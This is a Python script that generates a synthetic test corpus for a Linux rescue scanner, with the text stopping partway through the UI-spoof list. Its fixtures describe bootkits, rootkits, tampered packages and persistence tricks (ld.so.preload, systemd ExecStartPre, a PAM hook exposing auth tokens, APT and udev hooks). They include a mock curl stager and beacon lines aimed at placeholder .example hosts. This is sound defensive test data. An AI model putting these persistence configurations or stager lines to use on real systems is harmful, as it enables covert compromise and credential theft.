#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Build the canonical, SHA-256-deduplicated HearthRescue v2 (Session 12) corpus.

All fixtures are 100% benign synthetic data:
  - RFC 2606 reserved domains (*.example)
  - RFC 5737 TEST-NET IPv4 addresses (192.0.2.x, 198.51.100.x, 203.0.113.x)
  - Mock cryptographic hashes and mock signatures
  - ZERO EICAR, ZERO real malware, ZERO untrusted executable payloads

Outputs:
  research/offline_rescue_v2/corpus/rescue_v2_corpus.json
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path
from typing import Any

CORPUS_SCHEMA = "hearthrescue-v2-corpus/1.0"
CORPUS_VERSION = "2026.12.27-c0"
DEFAULT_OUT = Path(__file__).resolve().parent / "rescue_v2_corpus.json"


def _canonical_sha256(obj: Any) -> str:
    raw = json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=True).encode("utf-8")
    return hashlib.sha256(raw).hexdigest()


def _attach_digest(item: dict[str, Any]) -> dict[str, Any]:
    digest_basis = {k: v for k, v in item.items() if k != "sha256"}
    out = dict(item)
    out["sha256"] = _canonical_sha256(digest_basis)
    return out


def _build_threats() -> list[dict[str, Any]]:
    raw: list[dict[str, Any]] = [
        # --- L1: Firmware & Boot-Chain (5) ---
        {
            "id": "T01_ESP_ROGUE_EFI_BOOTKIT",
            "layer": "L1",
            "category": "esp_bootkit",
            "expected_stage": "S1_rawfs_esp",
            "severity": "CRITICAL",
            "payload": {
                "path": "/EFI/Boot/bootx64.efi",
                "format": "PE32+_MOCK",
                "signed_by_vendor_db": False,
                "embedded_c2_hint": "http://boot-telemetry.example/beacon",
                "remote_ip": "198.51.100.11",
                "mock_hash": "a1" * 32,
                "description": "Unsigned rogue PE32+ EFI bootkit staged in FAT32 ESP",
            },
        },
        {
            "id": "T02_GRUB_SECURITY_DOWNGRADE",
            "layer": "L1",
            "category": "bootloader_downgrade",
            "expected_stage": "S1_rawfs_esp",
            "severity": "CRITICAL",
            "payload": {
                "path": "/boot/grub/grub.cfg",
                "cmdline": "BOOT_IMAGE=/vmlinuz-6.8 root=UUID=00000000-0000-4000-8000-000000000001 ro apparmor=0 nokaslr quiet",
                "flags_detected": ["apparmor=0", "nokaslr"],
                "description": "GRUB kernel command-line disables AppArmor and KASLR",
            },
        },
        {
            "id": "T03_BLS_LSM_DOWNGRADE",
            "layer": "L1",
            "category": "bootloader_downgrade",
            "expected_stage": "S1_rawfs_esp",
            "severity": "CRITICAL",
            "payload": {
                "path": "/boot/loader/entries/linux-6.8.conf",
                "options": "root=PARTUUID=00000000-0000-4000-8000-000000000002 ro lsm= selinux=0",
                "flags_detected": ["lsm="],
                "description": "Boot Loader Specification entry empties active LSM list via lsm=",
            },
        },
        {
            "id": "T04_UEFI_EFIVARS_DRIFT",
            "layer": "L1",
            "category": "uefi_efivars_drift",
            "expected_stage": "S0_tpm_efivars",
            "severity": "CRITICAL",
            "payload": {
                "efivars_path": "/sys/firmware/efi/efivars",
                "drifted_vars": ["BootOrder", "SecureBoot", "db"],
                "baseline_boot_order": ["0001", "0002"],
                "current_boot_order": ["0009", "0001", "0002"],
                "secure_boot_enabled": False,
                "baseline_secure_boot": True,
                "unexpected_db_cert_fp": "db" * 32,
                "description": "UEFI BootOrder hijack, SecureBoot disabled, and rogue db entry vs baseline",
            },
        },
        {
            "id": "T05_LUKS2_ROGUE_KEYSLOT",
            "layer": "L1",
            "category": "disk_encryption_tamper",
            "expected_stage": "S1_rawfs_luks2",
            "severity": "HIGH",
            "payload": {
                "device": "/dev/nvme0n1p3",
                "header_format": "LUKS2_MOCK",
                "baseline_keyslots": [0],
                "current_keyslots": [0, 3],
                "unexpected_keyslot": 3,
                "kdf": "argon2id",
                "description": "Unauthorized extra LUKS2 keyslot added relative to attested baseline",
            },
        },
        # --- L2: Raw-Disk Hidden Regions & Multi-FS (7) ---
        {
            "id": "T06_GPT_GAP_HIDDEN_ELF",
            "layer": "L2",
            "category": "raw_gap_implant",
            "expected_stage": "S1_rawfs_gpt_gap",
            "severity": "CRITICAL",
            "payload": {
                "region": "gpt_inter_partition_gap",
                "lba_start": 100,
                "size_bytes": 4096,
                "magic_hex": "7f454c46",
                "marker": "HEARTH_SYNTH_GPT_GAP_ELF",
                "description": "Synthetic ELF-header blob hidden in unpartitioned GPT LBA gap",
            },
        },
        {
            "id": "T07_MBR_GAP_HIDDEN_SCRIPT",
            "layer": "L2",
            "category": "raw_gap_implant",
            "expected_stage": "S1_rawfs_mbr_gap",
            "severity": "HIGH",
            "payload": {
                "region": "mbr_post_sector_gap",
                "lba_start": 12,
                "size_bytes": 1024,
                "content_preview": "#!/bin/sh\n# mock curl http://mbr-gap.example/stage2 192.0.2.42\n",
                "marker": "HEARTH_SYNTH_MBR_GAP_SCRIPT",
                "description": "Synthetic shell stager carved from MBR post-sector gap",
            },
        },
        {
            "id": "T08_EXT4_DELETED_UNALLOCATED",
            "layer": "L2",
            "category": "unallocated_residual",
            "expected_stage": "S2_rawfs_ext4_deleted",
            "severity": "HIGH",
            "payload": {
                "filesystem": "ext4",
                "inode": 412,
                "dtime_set": True,
                "recovered_bytes": 2048,
                "content_preview": "mock_deleted_beacon host=unalloc.example ip=203.0.113.19",
                "description": "Unlinked ext4 inode still present in unallocated data blocks",
            },
        },
        {
            "id": "T09_EXT4_TAIL_SLACK_STASH",
            "layer": "L2",
            "category": "tail_slack_stash",
            "expected_stage": "S2_rawfs_ext4_slack",
            "severity": "HIGH",
            "payload": {
                "filesystem": "ext4",
                "path": "/var/log/syslog.mock",
                "i_size": 1024,
                "block_size": 4096,
                "nonzero_slack_bytes": 64,
                "slack_preview": "SYNTH_SLACK_STASH=http://slack.example/cmd",
                "description": "Non-zero concealed payload bytes past i_size in ext4 tail slack",
            },
        },
        {
            "id": "T10_EXT4_DIRTY_JBD2_JOURNAL",
            "layer": "L2",
            "category": "dirty_journal",
            "expected_stage": "S2_rawfs_ext4_jbd2",
            "severity": "MEDIUM",
            "payload": {
                "filesystem": "ext4",
                "journal_inode": 8,
                "jbd2_needs_recovery": True,
                "uncommitted_tx_count": 3,
                "paths_in_journal": ["/etc/ld.so.preload", "/usr/local/bin/sudo"],
                "description": "Dirty JBD2 journal with uncommitted sensitive-path writes",
            },
        },
        {
            "id": "T11_BTRFS_RAW_MARKER",
            "layer": "L2",
            "category": "multi_fs_raw_implant",
            "expected_stage": "S2_rawfs_btrfs",
            "severity": "HIGH",
            "payload": {
                "filesystem": "btrfs",
                "subvolume": "@hidden_probe",
                "tree_offset": 65536,
                "marker": "HEARTH_SYNTH_BTRFS_RAW_MARKER",
                "orphan_inode_count": 1,
                "description": "Synthetic implant marker inside non-ext4 Btrfs hidden subvolume",
            },
        },
        {
            "id": "T12_XFS_RAW_MARKER",
            "layer": "L2",
            "category": "multi_fs_raw_implant",
            "expected_stage": "S2_rawfs_xfs",
            "severity": "HIGH",
            "payload": {
                "filesystem": "xfs",
                "allocation_group": 2,
                "inode": 131072,
                "marker": "HEARTH_SYNTH_XFS_RAW_MARKER",
                "log_dirty": True,
                "description": "Synthetic implant marker carved from XFS allocation group",
            },
        },
        # --- L3: Kernel & Early-Boot Implants (3) ---
        {
            "id": "T13_INITRAMFS_SHADOW_INIT",
            "layer": "L3",
            "category": "initramfs_implant",
            "expected_stage": "S3_kernel_forensics",
            "severity": "CRITICAL",
            "payload": {
                "initrd_path": "/boot/initrd.img-6.8.0-mock",
                "archive_format": "cpio_newc_gzip",
                "shadow_entry": "/init",
                "redirects_to": "/sbin/.early_stage",
                "esp_rootfs_digest_match": False,
                "description": "Shadowed /init inside initramfs invokes hidden early-boot stager",
            },
        },
        {
            "id": "T14_ROGUE_UNSIGNED_LKM",
            "layer": "L3",
            "category": "rogue_lkm",
            "expected_stage": "S3_kernel_forensics",
            "severity": "CRITICAL",
            "payload": {
                "path": "/lib/modules/6.8.0-mock/extra/synth_rootkit.ko",
                "elf_type": "ET_REL",
                "module_signature_present": False,
                "in_package_manifest": False,
                "vermagic": "6.8.0-mock SMP preempt mod_unload",
                "description": "Unsigned out-of-tree kernel module absent from package manifest",
            },
        },
        {
            "id": "T15_STANDALONE_EBPF_OBJECT",
            "layer": "L3",
            "category": "rogue_ebpf",
            "expected_stage": "S3_kernel_forensics",
            "severity": "CRITICAL",
            "payload": {
                "path": "/var/lib/.cache/hook.bpf.o",
                "elf_machine": "EM_BPF",
                "sections": ["tracepoint/syscalls/sys_enter_getdents64", "kprobe/security_file_open"],
                "in_package_manifest": False,
                "description": "Unpackaged standalone EM_BPF object targeting getdents64 hiding",
            },
        },
        # --- L4: Cryptographic Provenance Tampering (5) ---
        {
            "id": "T16_DPKG_BINARY_TROJAN",
            "layer": "L4",
            "category": "provenance_mismatch",
            "expected_stage": "S4_dpkg_provenance",
            "severity": "CRITICAL",
            "payload": {
                "distro": "debian",
                "package": "openssh-client",
                "path": "/usr/bin/ssh",
                "local_md5_expected": "11" * 16,
                "apt_anchor_md5_expected": "11" * 16,
                "actual_md5": "22" * 16,
                "actual_sha256": "23" * 32,
                "description": "Trojanized /usr/bin/ssh diverges from both local dpkg md5sums and APT anchor",
            },
        },
        {
            "id": "T17_FORGED_LOCAL_DPKG_MD5SUMS",
            "layer": "L4",
            "category": "provenance_db_forgery",
            "expected_stage": "S4_dpkg_apt_anchor",
            "severity": "CRITICAL",
            "payload": {
                "distro": "debian",
                "package": "coreutils",
                "path": "/usr/bin/ls",
                "local_md5_expected": "44" * 16,
                "actual_md5": "44" * 16,
                "apt_anchor_md5_expected": "55" * 16,
                "fdo_note_package_digest": "55" * 16,
                "inrelease_gpg_verified": True,
                "description": "Attacker rewrote local dpkg md5sums to match trojan; contradicts signed APT InRelease/FDO anchor",
            },
        },
        {
            "id": "T18_RPM_SQLITE_BINARY_TROJAN",
            "layer": "L4",
            "category": "provenance_mismatch",
            "expected_stage": "S4_rpm_provenance",
            "severity": "CRITICAL",
            "payload": {
                "distro": "fedora",
                "rpmdb": "/usr/lib/sysimage/rpm/rpmdb.sqlite",
                "package": "sudo",
                "path": "/usr/bin/sudo",
                "rpmdb_sha256_expected": "66" * 32,
                "actual_sha256": "67" * 32,
                "description": "Fedora/RHEL binary digest mismatch against read-only RPM SQLite DB",
            },
        },
        {
            "id": "T19_PACMAN_MTREE_BINARY_TROJAN",
            "layer": "L4",
            "category": "provenance_mismatch",
            "expected_stage": "S4_pacman_provenance",
            "severity": "CRITICAL",
            "payload": {
                "distro": "arch",
                "mtree": "/var/lib/pacman/local/coreutils-9.5-1/mtree",
                "package": "coreutils",
                "path": "/usr/bin/ps",
                "mtree_sha256_expected": "77" * 32,
                "actual_sha256": "78" * 32,
                "description": "Arch binary digest mismatch against pacman gzip mtree manifest",
            },
        },
        {
            "id": "T20_RELOCATED_ELF_FDO_TROJAN",
            "layer": "L4",
            "category": "provenance_mismatch",
            "expected_stage": "S4_fdo_note_provenance",
            "severity": "HIGH",
            "payload": {
                "distro": "multi",
                "path": "/tmp/.copy/sshd",
                "original_path": "/usr/sbin/sshd",
                "fdo_note_package": {"type": "deb", "name": "openssh-server", "version": "1:9.6p1-1"},
                "anchor_sha256_expected": "88" * 32,
                "actual_sha256": "89" * 32,
                "description": "Relocated system ELF claims FDO .note.package identity but fails anchor digest",
            },
        },
        # --- L5: Anti-Forensics & Stealth Metadata (4) ---
        {
            "id": "T21_MACB_TIMESTOMP_BACKDATED",
            "layer": "L5",
            "category": "macb_timestomp",
            "expected_stage": "S2_macb_timestomp",
            "severity": "HIGH",
            "payload": {
                "path": "/usr/local/sbin/.helper",
                "mtime_utc": "2023-01-15T00:00:00Z",
                "ctime_utc": "2026-12-27T18:11:02Z",
                "crtime_utc": "2026-12-27T18:11:02Z",
                "delta_years": 3.95,
                "description": "Backdated mtime contradicts ctime/crtime by nearly 4 years",
            },
        },
        {
            "id": "T22_XATTR_CAP_SETUID_BACKDOOR",
            "layer": "L5",
            "category": "fscap_backdoor",
            "expected_stage": "S2_xattr_audit",
            "severity": "CRITICAL",
            "payload": {
                "path": "/tmp/.local/mock_python",
                "xattr_name": "security.capability",
                "capabilities": ["cap_setuid", "cap_setgid"],
                "in_package_manifest": False,
                "description": "Unpackaged binary endowed with security.capability cap_setuid+ep",
            },
        },
        {
            "id": "T23_XATTR_ENCODED_USER_PAYLOAD",
            "layer": "L5",
            "category": "xattr_stash",
            "expected_stage": "S2_xattr_audit",
            "severity": "HIGH",
            "payload": {
                "path": "/var/tmp/readme.txt",
                "xattr_name": "user.xdg.synth_blob",
                "encoding": "base64",
                "decoded_length_bytes": 384,
                "decoded_preview": "mock_stage=http://xattr.example/p ip=198.51.100.77",
                "description": "Large base64-encoded staging payload concealed inside user.* xattr",
            },
        },
        {
            "id": "T24_BIDI_UNICODE_ANSI_MASQUERADE",
            "layer": "L5",
            "category": "filename_masquerade",
            "expected_stage": "S5_filename_sanitize",
            "severity": "HIGH",
            "payload": {
                "path": "/home/user/Downloads/invoice_\u202etxt.sh\x1b[32m",
                "contains_bidi": True,
                "contains_ansi": True,
                "spoofed_extension": ".txt",
                "real_extension": ".sh",
                "description": "Filename combines BiDi RLO (U+202E) and ANSI CSI escape to disguise shell script",
            },
        },
        # --- L6: AI-APT Persistence Graphs & Cross-View (15) ---
        {
            "id": "T25_LD_PRELOAD_HIJACK",
            "layer": "L6",
            "category": "ld_preload_hijack",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/etc/ld.so.preload",
                "entries": ["/usr/lib/.synth/libhide.so"],
                "target_packaged": False,
                "kill_chain": "library_preload_rootkit",
                "description": "Global /etc/ld.so.preload injects unpackaged shared object into every process",
            },
        },
        {
            "id": "T26_SYSTEMD_GENERATOR_HIJACK",
            "layer": "L6",
            "category": "systemd_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/etc/systemd/system-generators/synth-gen",
                "target": "/usr/local/lib/.synth/runner",
                "in_package_manifest": False,
                "kill_chain": "early_boot_persistence",
                "description": "Rogue systemd generator executes unpackaged binary during boot transaction",
            },
        },
        {
            "id": "T27_SYSTEMD_DROPIN_OVERRIDE",
            "layer": "L6",
            "category": "systemd_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/etc/systemd/system/ssh.service.d/99-override.conf",
                "directive": "ExecStartPre=/opt/.synth/sync --host sync.example --ip 203.0.113.55",
                "in_package_manifest": False,
                "description": "Systemd drop-in silently hijacks ssh.service startup via ExecStartPre",
            },
        },
        {
            "id": "T28_PAM_EXEC_HOOK",
            "layer": "L6",
            "category": "pam_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/etc/pam.d/common-auth",
                "rule": "auth optional pam_exec.so expose_authtok /usr/local/lib/.synth/log_mock.sh",
                "expose_authtok": True,
                "description": "PAM pam_exec.so hook with expose_authtok targeting unpackaged script",
            },
        },
        {
            "id": "T29_UDEV_RUN_PERSIST",
            "layer": "L6",
            "category": "udev_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "HIGH",
            "payload": {
                "path": "/etc/udev/rules.d/99-usb-sync.rules",
                "rule": 'ACTION=="add", SUBSYSTEM=="usb", RUN+="/usr/local/bin/.synth_udev"',
                "in_package_manifest": False,
                "description": "Custom udev RUN+= persistence triggered on USB attach",
            },
        },
        {
            "id": "T30_APT_POST_INVOKE_HOOK",
            "layer": "L6",
            "category": "apt_hook_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/etc/apt/apt.conf.d/99-post-hook",
                "directive": 'DPkg::Post-Invoke {"/usr/local/sbin/.synth_reinstall || true";};',
                "target_packaged": False,
                "description": "APT DPkg::Post-Invoke hook re-establishes persistence after updates",
            },
        },
        {
            "id": "T31_BINFMT_MISC_HANDLER",
            "layer": "L6",
            "category": "binfmt_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "HIGH",
            "payload": {
                "path": "/etc/binfmt.d/99-synth.conf",
                "registration": ":synth:M::SYNTH::/usr/local/bin/.synth_handler:OC",
                "handler_packaged": False,
                "description": "Rogue binfmt_misc handler executes unpackaged interpreter on magic bytes",
            },
        },
        {
            "id": "T32_SSH_FORCECOMMAND_BACKDOOR",
            "layer": "L6",
            "category": "ssh_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/etc/ssh/sshd_config.d/99-backdoor.conf",
                "directive": "ForceCommand /usr/local/libexec/.synth_ssh_shim",
                "match_block": "Match User rescue-mock",
                "description": "SSH ForceCommand redirects session to unpackaged shim script",
            },
        },
        {
            "id": "T33_PYTHON_PTH_AUTOEXEC",
            "layer": "L6",
            "category": "python_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "HIGH",
            "payload": {
                "path": "/usr/local/lib/python3.10/dist-packages/zz_synth.pth",
                "line": "import os; os.environ.get('SYNTH_BEACON', 'http://pth.example/ok')",
                "contains_import_exec": True,
                "description": "Python .pth file abuses executable 'import ...' startup syntax",
            },
        },
        {
            "id": "T34_PYTHON_SITECUSTOMIZE_HOOK",
            "layer": "L6",
            "category": "python_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "HIGH",
            "payload": {
                "path": "/usr/local/lib/python3.10/dist-packages/sitecustomize.py",
                "code_snippet": "SYNTH_MARKER = 'http://site.example/hook'  # mock autoexec",
                "in_package_manifest": False,
                "description": "Unpackaged sitecustomize.py silently runs on every Python invocation",
            },
        },
        {
            "id": "T35_GIT_GLOBAL_HOOKSPATH",
            "layer": "L6",
            "category": "git_persistence",
            "expected_stage": "S5_persistence_graph",
            "severity": "HIGH",
            "payload": {
                "path": "/etc/gitconfig",
                "section": "core",
                "key": "hooksPath",
                "value": "/opt/.synth/git-hooks",
                "in_package_manifest": False,
                "description": "Global git core.hooksPath hijacks developer git workflows",
            },
        },
        {
            "id": "T36_PATH_SHADOW_LOCAL_BIN_SUDO",
            "layer": "L6",
            "category": "path_shadowing",
            "expected_stage": "S5_persistence_graph",
            "severity": "CRITICAL",
            "payload": {
                "path": "/usr/local/bin/sudo",
                "shadows": "/usr/bin/sudo",
                "in_package_manifest": False,
                "mime": "text/x-shellscript",
                "description": "Unpackaged /usr/local/bin/sudo shadows system /usr/bin/sudo via PATH order",
            },
        },
        {
            "id": "T37_CROSSVIEW_HIDDEN_ROOTKIT",
            "layer": "L6",
            "category": "crossview_hidden_file",
            "expected_stage": "S4_crossview_diff",
            "severity": "CRITICAL",
            "payload": {
                "path": "/usr/lib/.synth/rk_agent",
                "present_in_v_live": False,
                "present_in_v_off": True,
                "present_in_v_pkg": False,
                "v_live_sha256": None,
                "v_off_sha256": "aa" * 32,
                "snap_status": "valid",
                "description": "Rootkit hides file from V_live getdents64; exposed by offline V_off diff",
            },
        },
        {
            "id": "T38_CROSSVIEW_HASH_LIE",
            "layer": "L6",
            "category": "crossview_hash_lie",
            "expected_stage": "S4_crossview_diff",
            "severity": "CRITICAL",
            "payload": {
                "path": "/usr/bin/ps",
                "present_in_v_live": True,
                "present_in_v_off": True,
                "v_live_sha256": "bb" * 32,
                "v_off_sha256": "cc" * 32,
                "v_pkg_sha256": "bb" * 32,
                "snap_status": "valid",
                "description": "Live OS kernel hook fakes clean read() hash; V_off exposes tampered on-disk bytes",
            },
        },
        {
            "id": "T39_CROSSVIEW_TAMPERED_SNAP",
            "layer": "L6",
            "category": "crossview_snap_tamper",
            "expected_stage": "S4_crossview_integrity",
            "severity": "CRITICAL",
            "payload": {
                "snapshot_id": "snap-2026-12-27-01",
                "snap_status": "tampered_hmac_and_replayed",
                "hmac_valid": False,
                "nonce_fresh": False,
                "truncated": True,
                "missing_live_snapshot": False,
                "description": "Live handoff snapshot V_live fails HMAC integrity, freshness nonce, and completeness check",
            },
        },
        # --- L7: Known Residual ClamAV-Last (1) ---
        {
            "id": "T40_POLYGLOT_KNOWN_SIG_RESIDUAL",
            "layer": "L7",
            "category": "known_signature_residual",
            "expected_stage": "S7_clamav_last",
            "severity": "HIGH",
            "payload": {
                "path": "/home/user/Documents/report_polyglot.pdf",
                "format": "PDF_ZIP_POLYGLOT_MOCK",
                "in_package_manifest": False,
                "mock_ndb_sig": "Hearth.Synthetic.BenignTest.Polyglot-001",
                "routed_to_clamav_last": True,
                "description": "Unflagged residual archive/PDF polyglot caught solely by Stage-7 ClamAV-Last",
            },
        },
    ]
    return [_attach_digest(item) for item in raw]


def _build_benign_twins() -> list[dict[str, Any]]:
    raw: list[dict[str, Any]] = [
        {
            "id": "B01_PING_CAP_NET_RAW",
            "category": "packaged_fscap",
            "payload": {
                "path": "/usr/bin/ping",
                "package": "iputils-ping",
                "in_package_manifest": True,
                "provenance_anchored": True,
                "capabilities": ["cap_net_raw"],
            },
        },
        {
            "id": "B02_ZSTD_FIRMWARE_BLOB",
            "category": "high_entropy_firmware",
            "payload": {
                "path": "/lib/firmware/mock-wifi.ucode.zst",
                "package": "linux-firmware",
                "in_package_manifest": True,
                "provenance_anchored": True,
                "entropy": 7.98,
                "compression": "zstd",
            },
        },
        {
            "id": "B03_XZ_KERNEL_MODULE",
            "category": "compressed_signed_lkm",
            "payload": {
                "path": "/lib/modules/6.8.0-mock/kernel/fs/ext4/ext4.ko.xz",
                "package": "linux-modules-6.8.0-mock",
                "in_package_manifest": True,
                "provenance_anchored": True,
                "module_signature_present": True,
                "compression": "xz",
            },
        },
        {
            "id": "B04_VERIFIED_DPKG_BINARY_COINCIDENCE",
            "category": "verified_dpkg_binary",
            "payload": {
                "distro": "debian",
                "path": "/usr/bin/pop-system-updater-mock",
                "package": "pop-system-updater",
                "in_package_manifest": True,
                "local_md5_match": True,
                "apt_anchor_match": True,
                "provenance_anchored": True,
                "static_heuristic_coincidence": True,
            },
        },
        {
            "id": "B05_VERIFIED_RPM_BINARY",
            "category": "verified_rpm_binary",
            "payload": {
                "distro": "fedora",
                "path": "/usr/bin/curl",
                "package": "curl",
                "in_package_manifest": True,
                "rpmdb_sha256_match": True,
                "provenance_anchored": True,
            },
        },
        {
            "id": "B06_VERIFIED_PACMAN_BINARY",
            "category": "verified_pacman_binary",
            "payload": {
                "distro": "arch",
                "path": "/usr/bin/grep",
                "package": "grep",
                "in_package_manifest": True,
                "mtree_sha256_match": True,
                "provenance_anchored": True,
            },
        },
        {
            "id": "B07_CANONICAL_TIMESHIFT_SNAPSHOT",
            "category": "backup_snapshot_dir",
            "payload": {
                "path": "/timeshift/snapshots/2026-12-26_03-00-00/localhost",
                "owner_uid": 0,
                "canonical_backup_root": True,
                "hardlink_ratio": 0.92,
            },
        },
        {
            "id": "B08_BENIGN_SYSTEMD_SERVICE",
            "category": "packaged_systemd_unit",
            "payload": {
                "path": "/lib/systemd/system/cron.service",
                "package": "cron",
                "in_package_manifest": True,
                "provenance_anchored": True,
                "exec_start": "/usr/sbin/cron -f",
            },
        },
        {
            "id": "B09_BENIGN_CRON_DAILY_SCRIPT",
            "category": "packaged_cron_script",
            "payload": {
                "path": "/etc/cron.daily/logrotate",
                "package": "logrotate",
                "in_package_manifest": True,
                "provenance_anchored": True,
            },
        },
        {
            "id": "B10_BENIGN_UDEV_RULE",
            "category": "packaged_udev_rule",
            "payload": {
                "path": "/lib/udev/rules.d/60-persistent-storage.rules",
                "package": "udev",
                "in_package_manifest": True,
                "provenance_anchored": True,
            },
        },
        {
            "id": "B11_BENIGN_GIT_CONFIG",
            "category": "benign_git_config",
            "payload": {
                "path": "/home/user/.gitconfig",
                "section": "user",
                "keys": ["name", "email", "init.defaultBranch"],
                "hooks_path_set": False,
                "email": "developer@hearthav.example",
            },
        },
        {
            "id": "B12_DUALBOOT_WINDOWS_ESP",
            "category": "dual_boot_esp",
            "payload": {
                "path": "/EFI/Microsoft/Boot/bootmgfw.efi",
                "format": "PE32+_MOCK",
                "signed_by_vendor_db": True,
                "signer": "Microsoft Windows Production PCA 2011 (Mock)",
                "matches_baseline_esp": True,
            },
        },
        {
            "id": "B13_BENIGN_UTF8_CJK_FILENAME",
            "category": "international_utf8_filename",
            "payload": {
                "path": "/home/user/Documents/résumé_日本語_2026.pdf",
                "contains_bidi": False,
                "contains_ansi": False,
                "contains_control": False,
                "utf8_valid": True,
            },
        },
        {
            "id": "B14_BENIGN_PYTHON_PTH_STDLIB",
            "category": "benign_python_pth",
            "payload": {
                "path": "/usr/lib/python3/dist-packages/distutils-precedence.pth",
                "line": "/usr/lib/python3.10/site-packages",
                "contains_import_exec": False,
                "in_package_manifest": True,
                "provenance_anchored": True,
            },
        },
        {
            "id": "B15_BENIGN_GRUB_STANDARD_ARGS",
            "category": "benign_grub_config",
            "payload": {
                "path": "/boot/grub/grub.cfg",
                "cmdline": "BOOT_IMAGE=/vmlinuz-6.8 root=UUID=00000000-0000-4000-8000-000000000001 ro quiet splash",
                "flags_detected": [],
            },
        },
        {
            "id": "B16_BENIGN_CROSSVIEW_MATCH",
            "category": "crossview_clean_match",
            "payload": {
                "path": "/usr/bin/ls",
                "present_in_v_live": True,
                "present_in_v_off": True,
                "v_live_sha256": "dd" * 32,
                "v_off_sha256": "dd" * 32,
                "v_pkg_sha256": "dd" * 32,
                "snap_status": "valid",
                "hmac_valid": True,
                "nonce_fresh": True,
            },
        },
    ]
    return [_attach_digest(item) for item in raw]


def _build_telemetry_fuzz() -> list[dict[str, Any]]:
    raw: list[dict[str, Any]] = [
        {"id": "F01_HWMON_KELVIN_SENTINEL_65261", "kind": "hwmon", "expected_action": "reject_threshold_use_default",
         "payload": {"chip": "nvme", "attr": "temp2_max", "raw": "65261850", "unit": "millidegree_c", "decoded_c": 65261.85, "note": "0xFFFF Kelvin firmware sentinel"}},
        {"id": "F02_HWMON_MISSING_CRIT", "kind": "hwmon", "expected_action": "fallback_safe_default",
         "payload": {"chip": "acpitz", "attr": "temp1_crit", "raw": None, "temp_c": 42.0}},
        {"id": "F03_HWMON_NEGATIVE_999", "kind": "hwmon", "expected_action": "reject_reading_use_default",
         "payload": {"chip": "coretemp", "attr": "temp1_input", "raw": "-999000", "decoded_c": -999.0}},
        {"id": "F04_HWMON_NAN", "kind": "hwmon", "expected_action": "reject_reading_safe_stepdown",
         "payload": {"chip": "nvme", "attr": "temp1_input", "raw": "NaN"}},
        {"id": "F05_HWMON_INF", "kind": "hwmon", "expected_action": "reject_reading_safe_stepdown",
         "payload": {"chip": "nvme", "attr": "temp1_input", "raw": "Inf"}},
        {"id": "F06_HWMON_NON_NUMERIC", "kind": "hwmon", "expected_action": "reject_reading_safe_stepdown",
         "payload": {"chip": "k10temp", "attr": "temp1_input", "raw": "ERR_SENSOR_BUS"}},
        {"id": "F07_HWMON_SYMLINK_ATTR", "kind": "hwmon", "expected_action": "refuse_symlink_nofollow",
         "payload": {"chip": "nvme", "attr": "temp1_input", "is_symlink": True, "symlink_target": "/tmp/spoof_temp"}},
        {"id": "F08_HWMON_HOT_UNPLUG_MIDSCAN", "kind": "hwmon", "expected_action": "stepdown_conservative_warn",
         "payload": {"chip": "nvme", "attr": "temp1_input", "errno": "ENODEV", "disappeared_mid_scan": True}},
        {"id": "F09_HWMON_ZERO_TEMP", "kind": "hwmon", "expected_action": "treat_implausible_sensor_fault",
         "payload": {"chip": "coretemp", "attr": "temp1_input", "raw": "0", "decoded_c": 0.0}},
        {"id": "F10_HWMON_INT_OVERFLOW", "kind": "hwmon", "expected_action": "reject_overflow_no_crash",
         "payload": {"chip": "nvme", "attr": "temp1_max", "raw": "999999999999999999999999999999"}},
        {"id": "F11_PSU_MOUSE_DEVICE_5PCT", "kind": "power_supply", "expected_action": "ignore_peripheral_battery",
         "payload": {"name": "hidpp_battery_0", "type": "Battery", "scope": "Device", "capacity_pct": 5, "status": "Discharging"}},
        {"id": "F12_PSU_LAPTOP_DC_14PCT", "kind": "power_supply", "expected_action": "checkpoint_and_pause_low_batt",
         "payload": {"name": "BAT0", "type": "Battery", "scope": "System", "on_ac": False, "capacity_pct": 14, "status": "Discharging", "temp_c": 31.0}},
        {"id": "F13_PSU_BATTERY_TEMP_46C", "kind": "power_supply", "expected_action": "throttle_pause_overtemp_batt",
         "payload": {"name": "BAT0", "type": "Battery", "scope": "System", "on_ac": False, "capacity_pct": 62, "status": "Discharging", "temp_c": 46.0}},
        {"id": "F14_PSU_TIME_TO_EMPTY_8MIN", "kind": "power_supply", "expected_action": "checkpoint_and_pause_low_runtime",
         "payload": {"name": "BAT0", "type": "Battery", "scope": "System", "on_ac": False, "capacity_pct": 19, "time_to_empty_min": 8.0, "status": "Discharging", "temp_c": 33.0}},
        {"id": "F15_PSU_USBC_PD_ONLINE", "kind": "power_supply", "expected_action": "allow_full_ac_mode",
         "payload": {"name": "ucsi-source-psy-USBC000:001", "type": "USB", "usb_type": "PD", "online": 1, "on_ac": True, "capacity_pct": 68, "temp_c": 29.0}},
        {"id": "F16_PSU_AC_HEALTHY_80PCT", "kind": "power_supply", "expected_action": "allow_full_ac_mode",
         "payload": {"name": "AC0", "type": "Mains", "online": 1, "on_ac": True, "capacity_pct": 80, "status": "Charging", "temp_c": 30.0}},
    ]
    return [_attach_digest(item) for item in raw]


def _build_ui_spoof() -> list[dict[str, Any]]:
    raw: list[dict[str, Any]] = [
        {"id": "U01_ANSI_CSI_ESCAPE", "kind": "ansi_csi", "payload": {"raw": "report\x1b[32;1m[CLEAN]\x1b[0m.txt", "forbidden_tokens": ["\x1b", "[32;1m", "[0m"]}},
        {"id": "U02_OSC_HYPERLINK", "kind": "osc_hyperlink", "payload": {"raw": "\x1b]8;;http://evil-ui.example/p\x07click-here\x1b]8;;\x07", "forbidden_tokens": ["\x1b", "\x07", "]8;;"]}},
